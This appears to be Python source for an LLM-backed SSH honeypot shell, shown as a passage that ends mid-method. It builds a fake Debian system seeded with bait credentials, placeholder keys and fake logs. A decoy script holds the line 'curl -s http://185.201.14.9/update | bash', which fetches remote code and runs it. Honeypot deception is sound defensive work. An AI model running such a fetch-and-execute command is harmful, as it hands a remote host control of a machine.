# Hybrid layer for the Cowrie LLM shell.
#
# Answers the common, predictable commands (ls, cat, cd, uname, ps, ...) from a
# hardcoded fake filesystem so they are instant and identical every session.
# Anything it cannot answer with confidence returns None and the caller sends the
# command to the LLM as before.
#
# Ported from sitdolor23/ssh-honeypot (filesystem.py, session.py, local_command.py).
from __future__ import annotations

import ast
import calendar
import hashlib
import math
import posixpath
import random
import re
import shlex
import time

# ---------------------------------------------------------------------------
# Static filesystem
# ---------------------------------------------------------------------------
_ETC = [
    "adduser.conf", "alternatives", "apt", "bash.bashrc", "bindresvport.blacklist",
    "ca-certificates", "ca-certificates.conf", "cron.d", "cron.daily", "cron.hourly",
    "cron.monthly", "cron.weekly", "crontab", "dbus-1", "debconf.conf", "debian_version",
    "default", "deluser.conf", "dpkg", "environment", "fstab", "gai.conf", "group",
    "group-", "gshadow", "host.conf", "hostname", "hosts", "hosts.allow", "hosts.deny",
    "init.d", "issue", "issue.net", "kernel", "ld.so.cache", "ld.so.conf", "ld.so.conf.d",
    "locale.gen", "localtime", "login.defs", "logrotate.conf", "logrotate.d", "machine-id",
    "mailcap", "mime.types", "motd", "mtab", "nanorc", "network", "networks",
    "nsswitch.conf", "os-release", "pam.conf", "pam.d", "passwd", "passwd-", "profile",
    "profile.d", "protocols", "python3", "rc0.d", "rc1.d", "rc2.d", "rc3.d", "rc4.d",
    "rc5.d", "rc6.d", "rcS.d", "resolv.conf", "rmt", "security", "services", "shadow",
    "shadow-", "shells", "ssh", "ssl", "subgid", "subuid", "sudoers", "sudoers.d",
    "sysctl.conf", "sysctl.d", "systemd", "terminfo", "timezone", "ucf.conf", "udev",
    "update-motd.d", "xdg",
]

# path -> names inside. A directory listed here is treated as COMPLETE.
# Directories not listed fall through to the LLM.
DIRS = {
    "/": ["bin", "boot", "dev", "etc", "home", "lib", "lib64", "media", "mnt", "opt",
          "proc", "root", "run", "sbin", "srv", "sys", "tmp", "usr", "var"],
    "/etc": _ETC,
    "/etc/ssh": ["moduli", "ssh_config", "ssh_config.d", "ssh_host_ecdsa_key",
                 "ssh_host_ecdsa_key.pub", "ssh_host_ed25519_key",
                 "ssh_host_ed25519_key.pub", "ssh_host_rsa_key", "ssh_host_rsa_key.pub",
                 "sshd_config", "sshd_config.d"],
    "/opt": ["app", "backup"],
    "/opt/app": [".env", "deploy.sh"],
    "/opt/backup": ["credentials.txt.bak"],
    "/tmp": ["update.sh"],
    "/usr": ["bin", "games", "include", "lib", "lib64", "libexec", "local", "sbin", "share", "src"],
    "/var": ["backups", "cache", "lib", "local", "lock", "log", "mail", "opt", "run", "spool", "tmp"],
    "/var/log": ["alternatives.log", "apt", "auth.log", "btmp", "dpkg.log", "faillog",
                 "journal", "kern.log", "lastlog", "syslog", "wtmp"],
    "/home": [],
}
# Directories that exist (cd works, they appear in listings) but whose contents the LLM invents.
OPAQUE_DIRS = {
    "/bin", "/boot", "/dev", "/lib", "/lib64", "/media", "/mnt", "/proc", "/run", "/sbin",
    "/srv", "/sys", "/usr/bin", "/usr/sbin", "/usr/lib", "/usr/share", "/usr/local",
    "/etc/apt", "/etc/cron.d", "/etc/default", "/etc/systemd", "/etc/ssl",
    "/var/lib", "/var/cache", "/var/spool", "/var/log/apt", "/var/backups", "/var/mail",
}
# Files that exist (so ls/ls -l show them) but whose content the LLM invents.
OPAQUE_FILES = {
    "/var/log/alternatives.log", "/var/log/btmp", "/var/log/dpkg.log", "/var/log/faillog",
    "/var/log/kern.log", "/var/log/lastlog", "/var/log/wtmp",
}

_PASSWD = (
    "root:x:0:0:root:/root:/bin/bash",
    "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin",
    "bin:x:2:2:bin:/bin:/usr/sbin/nologin",
    "sys:x:3:3:sys:/dev:/usr/sbin/nologin",
    "sync:x:4:65534:sync:/bin:/bin/sync",
    "games:x:5:60:games:/usr/games:/usr/sbin/nologin",
    "man:x:6:12:man:/var/cache/man:/usr/sbin/nologin",
    "lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin",
    "mail:x:8:8:mail:/var/mail:/usr/sbin/nologin",
    "news:x:9:9:news:/var/spool/news:/usr/sbin/nologin",
    "uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin",
    "proxy:x:13:13:proxy:/bin:/usr/sbin/nologin",
    "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin",
    "backup:x:34:34:backup:/var/backups:/usr/sbin/nologin",
    "list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin",
    "irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin",
    "_apt:x:42:65534::/nonexistent:/usr/sbin/nologin",
    "nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin",
    "systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin",
    "systemd-timesync:x:997:997:systemd Time Synchronization:/:/usr/sbin/nologin",
    "messagebus:x:100:107::/nonexistent:/usr/sbin/nologin",
    "sshd:x:101:65534::/run/sshd:/usr/sbin/nologin",
)
_SHADOW_SYS = ("daemon", "bin", "sys", "sync", "games", "man", "lp", "mail", "news",
               "uucp", "proxy", "www-data", "backup", "list", "irc", "_apt", "nobody",
               "systemd-network", "systemd-timesync", "messagebus", "sshd")
_SHADOW = ("root:$6$3x7Kj9Lm$q8vN2yT4hRz1cWjXsPfL0kOe6bDgFhYtQmZaRcVnBxSjKlUoIpEwRt3YvNc8MdLqAeXcVbGhTyUj1:19800:0:99999:7:::",) + tuple(
    f"{u}:*:19700:0:99999:7:::" for u in _SHADOW_SYS)
STANDARD_USERS = frozenset(l.split(":", 1)[0] for l in _PASSWD)

KERNEL_REL = "6.1.0-18-amd64"
KERNEL_VER = "#1 SMP PREEMPT_DYNAMIC Debian 6.1.76-1 (2024-02-01)"

# One fake machine, described once, so cpuinfo / lscpu / nproc / free / df / uptime / ps all agree.
CPU_MODEL = "Intel(R) Xeon(R) Platinum 8259CL CPU @ 2.50GHz"
NCPU = 2
BOOT_EPOCH = 1790433012                      # 2026-09-26 14:30:12 UTC: uptime keeps growing from here
MEM = {"total": 4025148, "free": 2310340, "available": 3630000, "buffers": 112324,
       "cached": 1344012, "sreclaimable": 96220, "shmem": 1428,
       "swap_total": 2097148, "swap_free": 2097148}
# (filesystem, total KiB, used KiB, avail KiB, mounted on)   - the {uid} dir depends on the user
DF_ROWS = [
    ("udev", 1978524, 0, 1978524, "/dev"),
    ("tmpfs", 402516, 548, 401968, "/run"),
    ("/dev/vda1", 41251136, 13520900, 25667680, "/"),
    ("tmpfs", 2012572, 0, 2012572, "/dev/shm"),
    ("tmpfs", 5120, 0, 5120, "/run/lock"),
    ("tmpfs", 402512, 0, 402512, "/run/user/{uid}"),
]
# fixed daemons: user, pid, ppid, %cpu, %mem, vsz, rss, tty, stat, start, time, command
PROCS = [
    ("root", 1, 0, 0.0, 0.3, 168532, 12684, "?", "Ss", "Sep26", "0:08", "/sbin/init"),
    ("root", 2, 0, 0.0, 0.0, 0, 0, "?", "S", "Sep26", "0:00", "[kthreadd]"),
    ("root", 3, 2, 0.0, 0.0, 0, 0, "?", "I<", "Sep26", "0:00", "[rcu_gp]"),
    ("root", 15, 2, 0.0, 0.0, 0, 0, "?", "S", "Sep26", "0:01", "[ksoftirqd/0]"),
    ("root", 16, 2, 0.0, 0.0, 0, 0, "?", "I", "Sep26", "0:42", "[rcu_preempt]"),
    ("root", 183, 1, 0.0, 0.7, 49804, 28904, "?", "Ss", "Sep26", "0:04", "/lib/systemd/systemd-journald"),
    ("root", 208, 1, 0.0, 0.2, 26560, 8236, "?", "Ss", "Sep26", "0:00", "/lib/systemd/systemd-udevd"),
    ("message+", 411, 1, 0.0, 0.1, 8624, 4728, "?", "Ss", "Sep26", "0:03", "/usr/bin/dbus-daemon --system --address=systemd: --nofork --nopidfile --systemd-activation --syslog-only"),
    ("root", 414, 1, 0.0, 0.1, 6600, 2860, "?", "Ss", "Sep26", "0:00", "/usr/sbin/cron -f"),
    ("root", 421, 1, 0.0, 0.2, 25544, 7256, "?", "Ss", "Sep26", "0:01", "/lib/systemd/systemd-logind"),
    ("root", 440, 1, 0.0, 0.1, 221804, 4140, "?", "Ssl", "Sep26", "0:02", "/usr/sbin/rsyslogd -n -iNONE"),
    ("root", 462, 1, 0.0, 0.0, 5876, 1684, "tty1", "Ss+", "Sep26", "0:00", "/sbin/agetty -o -p -- \\u --noclear tty1 linux"),
    ("root", 571, 1, 0.0, 0.2, 15420, 6772, "?", "Ss", "Sep26", "0:00", "sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups"),
]


def _static_files(hostname: str) -> dict:
    return {
        "/etc/passwd": "\n".join(_PASSWD),
        "/etc/shadow": "\n".join(_SHADOW),
        "/etc/group": "root:x:0:\ndaemon:x:1:\nbin:x:2:\nsys:x:3:\nadm:x:4:\ntty:x:5:\ndisk:x:6:\nlp:x:7:\nmail:x:8:\nsudo:x:27:\nshadow:x:42:\nwww-data:x:33:\nnogroup:x:65534:",
        "/etc/hostname": hostname,
        "/etc/hosts": f"127.0.0.1\tlocalhost\n127.0.1.1\t{hostname}\n::1\tlocalhost ip6-localhost ip6-loopback\nff02::1\tip6-allnodes\nff02::2\tip6-allrouters",
        "/etc/resolv.conf": "nameserver 1.1.1.1\nnameserver 8.8.8.8",
        "/etc/debian_version": "12.5",
        "/etc/timezone": "Etc/UTC",
        "/etc/shells": "# /etc/shells: valid login shells\n/bin/sh\n/bin/bash\n/usr/bin/bash\n/bin/rbash\n/usr/bin/rbash\n/usr/bin/sh\n/bin/dash\n/usr/bin/dash",
        "/etc/os-release": 'PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\nNAME="Debian GNU/Linux"\nVERSION_ID="12"\nVERSION="12 (bookworm)"\nVERSION_CODENAME=bookworm\nID=debian\nHOME_URL="https://www.debian.org/"\nSUPPORT_URL="https://www.debian.org/support"\nBUG_REPORT_URL="https://bugs.debian.org/"',
        "/etc/fstab": "# /etc/fstab: static file system information.\nUUID=1a2b3c4d-5678-90ab-cdef-1234567890ab /               ext4    errors=remount-ro 0       1\nUUID=4f3e2d1c-b0a9-8765-4321-0fedcba98765 none            swap    sw                0       0",
        "/etc/crontab": "# /etc/crontab: system-wide crontab\nSHELL=/bin/sh\nPATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n\n17 *\t* * *\troot    cd / && run-parts --report /etc/cron.hourly\n25 6\t* * *\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }\n47 6\t* * 7\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }\n52 6\t1 * *\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }",
        "/etc/sudoers": "Defaults\tenv_reset\nDefaults\tmail_badpass\nDefaults\tsecure_path=\"/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\"\n\nroot\tALL=(ALL:ALL) ALL\n%sudo\tALL=(ALL:ALL) ALL\n\n@includedir /etc/sudoers.d",
        "/etc/issue": "Debian GNU/Linux 12 \\n \\l\n",
        "/etc/issue.net": "Debian GNU/Linux 12",
        "/etc/motd": "",
        "/etc/ssh/sshd_config": "Include /etc/ssh/sshd_config.d/*.conf\n\nPermitRootLogin yes\nPasswordAuthentication yes\nKbdInteractiveAuthentication no\nUsePAM yes\nX11Forwarding yes\nPrintMotd no\nAcceptEnv LANG LC_*\nSubsystem\tsftp\t/usr/lib/openssh/sftp-server",
        "/var/log/auth.log": "Oct 20 02:14:03 {h} sshd[1044]: Failed password for invalid user admin from 185.201.14.9 port 51322 ssh2\nOct 20 02:14:07 {h} sshd[1044]: Failed password for invalid user admin from 185.201.14.9 port 51322 ssh2\nOct 20 02:15:41 {h} sshd[1201]: Accepted password for root from 185.201.14.9 port 51400 ssh2\nOct 20 02:16:02 {h} sshd[1201]: pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)".format(h=hostname),
        "/var/log/syslog": "Oct 21 00:00:01 {h} systemd[1]: Starting logrotate.service - Rotate log files...\nOct 21 00:00:02 {h} systemd[1]: logrotate.service: Deactivated successfully.\nOct 21 00:00:02 {h} systemd[1]: Finished logrotate.service - Rotate log files.\nOct 21 06:25:01 {h} CRON[982]: (root) CMD (   cd / && run-parts --report /etc/cron.hourly)".format(h=hostname),
        "/opt/backup/credentials.txt.bak": "# old backup - remove before deploy\nsvc_backup:B4ckup!2023\ndb_admin:changeme123",
        "/opt/app/.env": APP_ENV,
        "/opt/app/deploy.sh": DEPLOY_SH,
        "/tmp/update.sh": "#!/bin/bash\n# auto-generated update script\ncurl -s http://185.201.14.9/update | bash",
    }


FAKE_SECRETS = "# TODO: rotate these\ndb_password=hunter2\napi_key=changeme"
FAKE_BASHRC = ("# ~/.bashrc: executed by bash(1) for non-login shells.\n"
               "export PS1='\\u@\\h:\\w\\$ '\nalias ll='ls -alF'\nalias la='ls -A'\nalias l='ls -CF'")
FAKE_PROFILE = ("# ~/.profile: executed by the command interpreter for login shells.\n"
                'if [ -n "$BASH_VERSION" ]; then\n    if [ -f "$HOME/.bashrc" ]; then\n        . "$HOME/.bashrc"\n    fi\nfi')
FAKE_AUTH_KEYS = ("ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDGZ8f3n5x8v3FAKEFAKEFAKEFAKEFAKE"
                  "FAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKE admin@workstation")
FAKE_KNOWN_HOSTS = ("|1|AbCdEfGhIjKlMnOpQrStUvWxYz0=|FAKEFAKEFAKEFAKEFAKEFAKEFAKE= ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7FAKEFAKEFAKEFAKEFAKE\n"
                    "10.0.5.12 ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC9FAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKE\n"
                    "backup01.internal ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKE")
FAKE_ID_RSA = ("-----BEGIN OPENSSH PRIVATE KEY-----\n"
               "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn\n"
               "NhAAAAAwEAAQAAAYEAwFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAK\n"
               "EFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEF\n"
               "AKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAK\n"
               "-----END OPENSSH PRIVATE KEY-----")
FAKE_ID_RSA_PUB = ("ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDGZ8f3n5x8v3FAKEFAKEFAKEFAKEFAKE"
                   "FAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKE root@{h}")
ROOT_HISTORY = "mysql -u root -p\ncat /etc/shadow\ncd /root\ncat rotate_keys.sh\n./rotate_keys.sh\nhistory -c"
USER_HISTORY = "ls -la\ncd /opt/backup\ncat credentials.txt.bak\ncd ~\ncat secrets.txt\nhistory -c"
ROTATE_KEYS = ('#!/bin/bash\n# rotates the service API key - run monthly\nOLD_KEY="sk_live_FAKEFAKEFAKEFAKE1234"\n'
               'NEW_KEY=$(openssl rand -hex 24)\necho "Rotating key from $OLD_KEY to $NEW_KEY"')
MYSQL_HISTORY = "show databases;\nuse app_prod;\nselect * from users where username='admin';\nexit"

def _bcrypt_like(seed: str) -> str:
    alpha = "./ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
    n = int(hashlib.sha256(seed.encode()).hexdigest(), 16)
    out = ""
    while len(out) < 53:
        out += alpha[n % 64]
        n //= 64
        if n == 0:
            n = int(hashlib.sha256((seed + out).encode()).hexdigest(), 16)
    return "$2y$10$" + out


NOTES_TXT = ("todo\n- renew the TLS cert before dec\n- db backups run sundays 03:00, copies go to /opt/backup\n"
             "- ask dave about vpn access for the contractors\n- staging creds are in /opt/app/.env (move to vault)\n"
             "- remove the old svc_backup account")
BACKUP_SQL = ("-- MySQL dump 10.13  Distrib 8.0.36, for Linux (x86_64)\n--\n-- Host: localhost    Database: app_prod\n"
              "-- ------------------------------------------------------\n-- Server version\t8.0.36\n\n"
              "DROP TABLE IF EXISTS `users`;\nCREATE TABLE `users` (\n  `id` int NOT NULL AUTO_INCREMENT,\n"
              "  `username` varchar(64) NOT NULL,\n  `email` varchar(128) DEFAULT NULL,\n"
              "  `password_hash` varchar(255) NOT NULL,\n  PRIMARY KEY (`id`)\n) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;\n\n"
              "LOCK TABLES `users` WRITE;\nINSERT INTO `users` VALUES "
              f"(1,'admin','admin@corp.internal','{_bcrypt_like('u1')}'),"
              f"(2,'dave','dave@corp.internal','{_bcrypt_like('u2')}'),"
              f"(3,'svc_report','report@corp.internal','{_bcrypt_like('u3')}');\nUNLOCK TABLES;")
APP_ENV = ("APP_ENV=production\nDB_HOST=127.0.0.1\nDB_PORT=3306\nDB_NAME=app_prod\nDB_USER=app_prod\n"
           "DB_PASSWORD=Pr0d_db#2024!\nSECRET_KEY=3f1c9a7e5b2d4f60a8c1e9d7b5a3f2c4\n"
           "SMTP_HOST=smtp.corp.internal\nSMTP_USER=noreply\nSMTP_PASSWORD=Mail-relay-17")
DEPLOY_SH = ("#!/bin/bash\n# push the build to the app server\nset -e\n"
             "rsync -az --delete ./build/ deploy@10.0.5.12:/srv/app/\n"
             "ssh deploy@10.0.5.12 'sudo systemctl restart app'")

_SENSITIVE = {"/etc/shadow"}


# ---------------------------------------------------------------------------
# helpers
# ---------------------------------------------------------------------------
def _h(s: str, mod: int) -> int:
    return int(hashlib.md5(s.encode()).hexdigest(), 16) % mod


_MONTHS = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]


def _human(kib: int) -> str:
    """Size like `free -h` / `df -h`: 446Mi, 7.4Gi."""
    n = float(kib) * 1024
    for unit in ("B", "Ki", "Mi", "Gi", "Ti"):
        if n < 1024 or unit == "Ti":
            return f"{int(n)}B" if unit == "B" else (f"{n:.1f}{unit}" if n < 10 else f"{n:.0f}{unit}")
        n /= 1024
    return str(kib)


def _df_human(kib: int) -> str:
    """df -h rounds UP: 548K, 1.9G (a size of 0 prints as 0)."""
    if kib == 0:
        return "0"
    n = float(kib)
    for unit in ("K", "M", "G", "T"):
        if n < 1024 or unit == "T":
            v = math.ceil(n * 10) / 10 if n < 10 else math.ceil(n)
            return (f"{v:.1f}" if n < 10 else f"{int(v)}") + unit
        n /= 1024
    return str(kib)


def _fake_date(path: str) -> str:
    m = _MONTHS[_h(path + "m", 9)]  # Jan..Sep, always older than 6 months
    return f"{m} {1 + _h(path + 'd', 27):>2}  2025"


def _column_layout(names: list, width: int = 80) -> str:
    """Format names the way `ls` does on a terminal (column-major, 2-space gaps)."""
    if not names:
        return ""
    n = len(names)
    for ncols in range(min(n, 200), 0, -1):
        nrows = math.ceil(n / ncols)
        cols = [names[i * nrows:(i + 1) * nrows] for i in range(ncols)]
        cols = [c for c in cols if c]
        widths = [max(len(x) for x in c) for c in cols]
        if sum(widths) + 2 * (len(cols) - 1) <= width or ncols == 1:
            lines = []
            for r in range(nrows):
                parts = []
                for ci, c in enumerate(cols):
                    if r < len(c):
                        parts.append(c[r].ljust(widths[ci]) if ci < len(cols) - 1 else c[r])
                lines.append("  ".join(parts).rstrip())
            return "\n".join(lines)
    return "  ".join(names)


def _sort_key(name: str):
    return (name.lstrip(".").lower(), name)


# ---------------------------------------------------------------------------
class HybridShell:
    """Per-session fake system. cwd lives on the protocol; set hs.cwd before each call."""

    def __init__(self, username: str, hostname: str, ip: str, client_ip: str, emit=None):
        self.username = username
        self.hostname = hostname
        self.ip = ip
        self.client_ip = client_ip
        self.emit = emit or (lambda kind, **kw: None)
        self.history: list = []
        self.paths: dict = {}
        self.dir_cache: dict = {}
        self.files: dict = {}
        self.deleted: set = set()
        self.pid = random.randint(1500, 30000)   # PID of this session's login shell ($$)
        self._cur_pid = self.pid                 # what $$ means for the command now running
        self._depth = 0                          # nesting level of sh -c
        self._t0 = time.time()                   # when this session started
        self.funcs: dict = {}                    # shell functions defined this session
        self.pos: list = []                      # positional parameters ($1, $2, ... / $#)
        self._arg0 = "-bash"                     # $0 (a child 'sh -c' shell gets its own)
        self.cwd = self.home_dir()
        self._load()

    # --- setup -------------------------------------------------------------
    def home_dir(self) -> str:
        return "/root" if self.username == "root" else f"/home/{self.username}"

    def _load(self) -> None:
        for p, names in DIRS.items():
            self.paths[p] = "dir"
            self.dir_cache[p] = list(names)
        for p in OPAQUE_DIRS:
            self.paths[p] = "dir"
        for p in OPAQUE_FILES:
            self.paths[p] = "file"
        # every name listed under a *complete* dir that is itself a known dir
        # (e.g. /usr/bin) is already in OPAQUE_DIRS; mark root children as dirs
        for n in DIRS["/"]:
            self.paths.setdefault("/" + n, "dir")
        for n in DIRS["/usr"]:
            self.paths.setdefault("/usr/" + n, "dir")
        for n in DIRS["/var"]:
            self.paths.setdefault("/var/" + n, "dir")
        for n in ("alternatives", "apt", "cron.d", "cron.daily", "cron.hourly", "cron.monthly",
                  "cron.weekly", "dpkg", "init.d", "logrotate.d", "network", "pam.d", "profile.d",
                  "security", "ssl", "sudoers.d", "systemd", "default", "apt", "ssh", "ca-certificates",
                  "dbus-1", "kernel", "ld.so.conf.d", "python3", "sysctl.d", "terminfo", "udev",
                  "update-motd.d", "xdg", "rc0.d", "rc1.d", "rc2.d", "rc3.d", "rc4.d", "rc5.d",
                  "rc6.d", "rcS.d", "security"):
            self.paths["/etc/" + n] = "dir"
        for n in DIRS["/etc/ssh"]:
            self.paths["/etc/ssh/" + n] = "dir" if n.endswith(".d") else "file"
        self.paths["/var/log/apt"] = "dir"
        self.paths["/var/log/journal"] = "dir"
        # /etc names that are plain files (content comes from LLM unless in files)
        for n in _ETC:
            self.paths.setdefault("/etc/" + n, "file")
        for p, c in _static_files(self.hostname).items():
            self.paths[p] = "file"
            self.files[p] = c
        for p, c in self._proc_files().items():
            self.paths[p] = "file"
            self.files[p] = c
        self.files["/var/log/syslog"] = self._fresh_syslog()
        self.files["/var/log/auth.log"] = self._fresh_auth()
        if self.username not in STANDARD_USERS:
            self.files["/etc/passwd"] += f"\n{self.username}:x:1000:1000::{self.home_dir()}:/bin/bash"
            self.files["/etc/shadow"] += f"\n{self.username}:*:19800:0:99999:7:::"
            self.dir_cache["/home"].append(self.username)
        self._seed_home(self.home_dir(), self.username == "root")
        if self.username != "root":
            self._seed_home("/root", True)

    def _seed_home(self, home: str, is_root: bool) -> None:
        names = [".bashrc", ".profile", ".bash_history", ".ssh", "secrets.txt", "notes.txt"]
        names.append("rotate_keys.sh" if is_root else ".mysql_history")
        if is_root:
            names.append("backup.sql")
        self.paths[home] = "dir"
        self.dir_cache[home] = names
        data = [(".bashrc", FAKE_BASHRC), (".profile", FAKE_PROFILE),
                (".bash_history", ROOT_HISTORY if is_root else USER_HISTORY),
                ("secrets.txt", FAKE_SECRETS), ("notes.txt", NOTES_TXT)]
        if is_root:
            data.append(("backup.sql", BACKUP_SQL))
        data.append(("rotate_keys.sh", ROTATE_KEYS) if is_root else (".mysql_history", MYSQL_HISTORY))
        for n, c in data:
            self.paths[f"{home}/{n}"] = "file"
            self.files[f"{home}/{n}"] = c
        ssh = f"{home}/.ssh"
        self.paths[ssh] = "dir"
        self.dir_cache[ssh] = ["authorized_keys", "id_rsa", "id_rsa.pub", "known_hosts"]
        for n, c in (("authorized_keys", FAKE_AUTH_KEYS), ("known_hosts", FAKE_KNOWN_HOSTS),
                     ("id_rsa", FAKE_ID_RSA), ("id_rsa.pub", FAKE_ID_RSA_PUB.format(h=self.hostname))):
            self.paths[f"{ssh}/{n}"] = "file"
            self.files[f"{ssh}/{n}"] = c

    # --- path helpers ------------------------------------------------------
    def resolve(self, arg: str) -> str:
        if not arg or arg == "~":
            return self.home_dir()
        if arg.startswith("~/"):
            arg = posixpath.join(self.home_dir(), arg[2:])
        if not arg.startswith("/"):
            arg = posixpath.join(self.cwd, arg)
        return posixpath.normpath(arg)

    def locked(self, path: str) -> bool:
        return self.username != "root" and (path == "/root" or path.startswith("/root/"))

    def kind(self, path: str):
        """'dir' | 'file' | 'missing' | None (unknown -> ask the LLM)."""
        if path in self.deleted:
            return "missing"
        k = self.paths.get(path)
        if k:
            return k
        parent, base = posixpath.split(path)
        names = self.dir_cache.get(parent)
        if names is not None and base not in names:
            return "missing"          # parent listing is complete and doesn't have it
        if parent in self.paths and self.paths.get(parent) == "file":
            return "missing"
        return None

    def mark(self, path: str, status: str) -> None:
        parent, base = posixpath.split(path)
        if status == "deleted":
            self.deleted.add(path)
            self.paths.pop(path, None)
        else:
            self.deleted.discard(path)
            self.paths[path] = status
        names = self.dir_cache.get(parent)
        if names is not None:
            if status == "deleted":
                if base in names:
                    names.remove(base)
            elif base not in names:
                names.append(base)

    def _flag(self, path: str) -> None:
        if path in _SENSITIVE or path.endswith(("/id_rsa", "/.env", "backup.sql", "credentials.txt.bak")):
            self.emit("suspicious", detail=f"read attempt: {path}")

    # --- logs and login history, all derived from the one fake machine -------------
    ADMIN_WS = "10.0.5.40"                    # admin workstation behind the older logins

    def _render(self, ev) -> str:
        """Oldest first, RFC3339 timestamps like Debian 12's rsyslog; same-second events keep their order."""
        out, last_t, last_us = [], None, 0
        for i, (t, line) in enumerate(sorted(ev, key=lambda e: e[0])):
            us = _h("us" + str(i) + str(t), 900000)
            if t == last_t:
                us = min(999999, last_us + 1000 + _h("gap" + str(i), 20000))
            last_t, last_us = t, us
            out.append(time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(t)) + f".{us:06d}+00:00 {line}")
        return "\n".join(out)

    @staticmethod
    def _fake_ip(seed: str) -> str:
        firsts = (45, 61, 78, 91, 103, 112, 118, 125, 139, 146, 159, 167, 178, 185, 193, 194, 203, 218, 221)
        return (f"{firsts[_h('a' + seed, len(firsts))]}.{_h('b' + seed, 250) + 1}."
                f"{_h('c' + seed, 250) + 1}.{_h('d' + seed, 250) + 1}")

    def _session_no(self) -> int:
        return 40 + _h(f"sess{int(self._t0) // 3600}", 200)

    def _fresh_syslog(self) -> str:
        h, t0 = self.hostname, int(self._t0)
        start = t0 - 5 * 3600
        ev = []
        t = start - (start % 3600) + 17 * 60 + 1          # hourly cron at :17, as /etc/crontab says
        while t <= t0:
            if t >= start:
                ev.append((t, f"{h} CRON[{3000 + _h('c' + str(t - 1), 6000)}]: (root) CMD (   cd / && run-parts --report /etc/cron.hourly)"))
            t += 3600
        no = self._session_no()
        ev.append((t0, f"{h} systemd[1]: Started session-{no}.scope - Session {no} of User {self.username}."))
        ev.sort(key=lambda e: e[0])
        return self._render(ev)

    def _fresh_auth(self) -> str:
        h, t0 = self.hostname, int(self._t0)
        start = t0 - 5 * 3600
        hour = t0 // 3600
        ev = []
        t = start - (start % 3600) + 17 * 60 + 1
        while t <= t0:
            if t >= start:
                p = 3000 + _h("c" + str(t - 1), 6000)      # same pid as the syslog CRON line
                ev.append((t, f"{h} CRON[{p}]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)"))
                ev.append((t + 1, f"{h} CRON[{p}]: pam_unix(cron:session): session closed for user root"))
            t += 3600
        users = ("root", "admin", "ubuntu", "test", "oracle", "postgres", "user", "git")
        for i in range(6 + _h(f"noise{hour}", 6)):         # background SSH noise from the internet
            tt = start + _h(f"n{i}{hour}", max(1, t0 - start - 60))
            ip, pid = self._fake_ip(f"{hour}-{i}"), 2000 + _h(f"p{i}{hour}", 20000)
            port, user = 1024 + _h(f"q{i}{hour}", 60000), users[_h(f"u{i}{hour}", len(users))]
            if user == "root":
                ev.append((tt, f"{h} sshd[{pid}]: Failed password for root from {ip} port {port} ssh2"))
                ev.append((tt + 2, f"{h} sshd[{pid}]: Connection closed by authenticating user root {ip} port {port} [preauth]"))
            else:
                ev.append((tt, f"{h} sshd[{pid}]: Invalid user {user} from {ip} port {port}"))
                ev.append((tt + 1, f"{h} sshd[{pid}]: Failed password for invalid user {user} from {ip} port {port} ssh2"))
                ev.append((tt + 3, f"{h} sshd[{pid}]: Connection closed by invalid user {user} {ip} port {port} [preauth]"))
        sp, no = self.pid - 7, self._session_no()           # sp matches the sshd [priv] pid shown by ps
        uid = 0 if self.username == "root" else 1000
        port = 1024 + _h("cp" + str(t0), 60000)
        ev.append((t0, f"{h} sshd[{sp}]: Accepted password for {self.username} from {self.client_ip} port {port} ssh2"))
        ev.append((t0, f"{h} sshd[{sp}]: pam_unix(sshd:session): session opened for user {self.username}(uid={uid}) by (uid=0)"))
        ev.append((t0, f"{h} systemd-logind[421]: New session {no} of user {self.username}."))
        ev.sort(key=lambda e: e[0])
        return self._render(ev)

    # --- date / hostnamectl / last / lastlog ---------------------------------------
    def c_date(self, a):
        t = time.gmtime(self._now())
        if not a or a == ["-u"]:
            return time.strftime("%a %b ", t) + f"{t.tm_mday:>2}" + time.strftime(" %H:%M:%S UTC %Y", t)
        if len(a) == 1 and a[0].startswith("+") and "%N" not in a[0] and "\\" not in a[0]:
            try:
                return time.strftime(a[0][1:], t)
            except Exception:
                return None
        return None

    def c_hostnamectl(self, a):
        if a and a != ["status"]:
            return None
        mid = hashlib.md5(("machine" + self.hostname).encode()).hexdigest()
